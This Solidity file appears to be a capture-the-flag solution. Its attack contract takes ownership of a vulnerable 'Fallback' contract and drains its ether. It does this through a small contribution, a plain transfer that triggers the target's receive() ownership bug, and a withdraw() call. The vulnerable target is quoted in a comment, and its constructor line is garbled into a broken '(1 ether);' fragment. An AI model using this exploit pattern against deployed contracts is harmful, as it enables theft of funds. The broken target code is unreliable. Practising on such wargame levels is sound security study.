// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract FallbackHack {
    address public owner;
    address payable public fallbackAddress;

    constructor(address payable _fallbackAddress) payable {
        owner = msg.sender;
        fallbackAddress = _fallbackAddress;
    }

    function contributeFallback() public {
        bool result;
        (result,) = fallbackAddress.call{value: 0.0001 ether}(abi.encodeWithSignature("contribute()"));
    }

    function takeOwnership() public {
        bool result;
        (result,) = fallbackAddress.call{value: 0.0001 ether}("");
    }

    function drainFallback() public {
        bool result;
        (result,) = fallbackAddress.call(abi.encodeWithSignature("withdraw()"));
    }

    receive() external payable {
        // This function is intentionally left empty to receive Ether
    }
}

/**
 *  This is the actual contract to hack
 * contract Fallback {
 *     mapping(address => uint256) public contributions;
 *     address public owner;
 *
 *     constructor() {
 *         owner = msg.sender;
 * (1 ether);
 *     }
 *
 *     modifier onlyOwner() {
 *         require(msg.sender == owner, "caller is not the owner");
 *         _;
 *     }
 *
 *     function contribute() public payable {
 *         require(msg.value < 0.001 ether);
 *         contributions[msg.sender] += msg.value;
 *         if (contributions[msg.sender] > contributions[owner]) {
 *             owner = msg.sender;
 *         }
 *     }
 *
 *     function getContribution() public view returns (uint256) {
 *         return contributions[msg.sender];
 *     }
 *
 *     function withdraw() public onlyOwner {
 *         payable(owner).transfer(address(this).balance);
 *     }
 *
 *     receive() external payable {
 *         require(msg.value > 0 && contributions[msg.sender] > 0);
 *         owner = msg.sender;
 *     }
 * }
 *
 */